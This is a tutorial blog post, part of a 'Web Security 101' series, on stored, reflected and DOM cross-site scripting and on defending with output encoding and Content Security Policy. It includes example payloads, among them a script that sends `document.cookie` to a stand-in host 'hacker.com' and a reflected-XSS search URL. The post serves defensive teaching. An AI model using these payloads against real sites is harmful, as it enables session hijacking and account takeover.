---
title: "Web Security 101: Part 3 - Cross-Site Scripting (XSS): When Input Becomes Code"
description: "Learn about the different types of Cross-Site Scripting (XSS) attacks—Stored, Reflected, and DOM—and how to mitigate them using encoding and CSP."
image: "https://miro.medium.com/v2/resize:fit:1400/format:webp/1*QZe4w4Pi8mlim4BKo9tzLQ.png"
date: 2026-03-26
series: "Web Security 101"
seriesSlug: "web-security-101"
seriesPart: 3
tags: ["web", "security", "xss", "frontend"]
readingTime: "5 min read"
featured: false
mediumUrl: "https://medium.com/@nithishraina0323/web-security-101-part-3-cross-site-scripting-xss-when-input-becomes-code-8d4471fef6ad"
---

![Cross-Site Scripting (XSS)](https://miro.medium.com/v2/resize:fit:1400/format:webp/1*QZe4w4Pi8mlim4BKo9tzLQ.png)

## The Pain Point: The Context Confusion

You built a comment section. A user posts "Hello!". It appears on the screen. Another user posts `<script>...code...</script>`. Suddenly, your website starts behaving strangely for everyone who views it.

Why does this happen? Browsers are incredibly obedient but somewhat naive. They read a web page from top to bottom. They cannot inherently tell the difference between:

1.  **Code** provided by the developer (You).
2.  **Data** provided by the user (The Input).

When the browser sees a `<` character followed by a tag name like `script` or `img`, it switches "context" from **displaying text** to **executing instructions**. XSS is simply the art of tricking the browser into making this switch when it shouldn't.

## 1. The Three Types of XSS

To defend against XSS, you must identify how the malicious payload travels from the attacker to the victim.

### A. Stored XSS

This is the most dangerous form because it is persistent.

- **The Mechanism:** The attacker plants the malicious script in your database (e.g., in a comment, a user profile bio, or a forum post).
- **The Trap:** Later, when _any_ victim (or hundreds of victims) loads the page, your server pulls that "comment" from the database and serves it to the victim's browser.
- **The Result:** The attack executes automatically just by viewing the page. No clicking required.

### B. Reflected XSS

This relies on social engineering. The payload is not in the database; it is in the link itself.

- **The Mechanism:** Many sites "reflect" input back to the user.
  - _You search for "apple"._
  - _The site says: "Results for **apple**"._
- **The Attack:** An attacker crafts a URL where the search term is a script: `example.com/search?q=<script>stealCookies()</script>`
- **The Trap:** The attacker sends this link via email or chat ("Hey, check out this product!"). When the victim clicks it, the request goes to your server. Your server unknowingly grabs the `q` parameter and renders it into the HTML: `<h1>Results for <script>...</h1>`.
- **The Result:** The script executes immediately in the victim's browser.

### C. DOM XSS

This is the trickiest one because the server isn't involved at all. The vulnerability exists entirely in your JavaScript code running on the client.

**Key Concepts:**

- **Source:** Where the data comes from (e.g., `location.hash`, `location.search`, `document.cookie`).
- **Sink:** Where the data is placed (e.g., `.innerHTML`, `document.write`).
- **The Vulnerability:** If you take data from a _Source_ and put it into a _Sink_ without cleaning it, the code executes.

**Vulnerable Example:**

```javascript
// Source: The attacker controls the URL fragment (#)
const userTag = window.location.hash.slice(1);

// Sink: innerHTML interprets strings as HTML code
// If URL is website.com#<img src=x onerror=alert(1)>
document.getElementById("profile").innerHTML = userTag;
```

## 2. What's the Worst That Can Happen?

Developers often think, "So what if an alert box pops up?" But XSS gives an attacker full control over the user's interaction with the application.

- **Session Hijacking (The "Keys to the Castle"):** Websites use cookies to remember you are logged in. JavaScript can read these via `document.cookie`.
  - _Attack Payload:_ `<script>fetch('https://hacker.com/steal?cookie=' + document.cookie)</script>`
  - _Result:_ The attacker gets your session ID and logs into your account without a password.
- **Trojan Actions:** The script can force the user's browser to perform actions silently.
  - _Example:_ On a banking site, an XSS script can trigger a POST request to `/transfer-money` in the background. The user sees nothing, but their money is gone.
- **Keylogging & Phishing:** An attacker can inject a fake login form ("Session expired, please login again") directly over your real page. When the user types their password, it is sent to the attacker.

## 3. Mitigation: Defense in Depth

You cannot "filter" your way out of XSS easily (blacklists almost always fail). You must use **Encoding** and **Boundaries**.

### A. Context-Aware Encoding (The Primary Defense)

Encoding means converting special characters into their safe HTML entity equivalents. This tells the browser: _"Display this character, do not interpret it."_

- `<` becomes `&lt;`
- `>` becomes `&gt;`
- `"` becomes `&quot;`

**The Difference:**

- **Raw Input:** `<script>alert(1)</script>` -> **Browser:** "Run this script!"
- **Encoded Input:** `&lt;script&gt;alert(1)&lt;/script&gt;` -> **Browser:** "Print the text `&lt;script&gt;alert(1)&lt;/script&gt;` on the screen."

**In Modern Frameworks:** React, Vue, and Angular do this _automatically_ for you.

```jsx
// React automatically encodes 'userInput'
// If userInput is "<script>...", React renders "&lt;script&gt;..."
<div>{userInput}</div>
```

**The Danger Zone:** Every framework has an "escape hatch" where you tell it to stop protecting you. Use these only if absolutely necessary and after sanitizing the data using a library like DOMPurify.

- React: `dangerouslySetInnerHTML`
- Vue: `v-html`
- Angular: `[innerHTML]`

### B. Content Security Policy (CSP) (The Safety Net)

Even with perfect coding, humans make mistakes. CSP is a browser feature that acts as a backup plan. It is an HTTP header returned by your server.

**Example Header:**

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted-analytics.com
```

**What it says:** "Hey Browser, for this page, ONLY load JavaScript files hosted on my own domain (`'self'`) or Google Analytics. If you see an inline script like `<script>...` or a script from `hacker.com`, **block it immediately**."

This neutralizes most XSS attacks because the attacker's injected script is forbidden from running by the policy.

## The Mystery Solved: The Broken Page

Remember the comment section that broke the whole page? That happened because you took data from the database and fed it directly to the browser using a dangerous method (like `.innerHTML` or PHP `echo` without escaping). The browser saw the special characters `<` and `>` and confused **data** (the user's comment) with **instructions** (HTML structure).

**How this knowledge saves you:** If you understood **Context-Aware Encoding**, you would have known that data must be "neutralized" before display. Instead of rendering `<script>`, your code would have converted it to `&lt;script&gt;`. The browser would then display the _text_ of the script to the user, but it would never _execute_ it. The page stays broken for no one, and the attacker's code becomes harmless text.
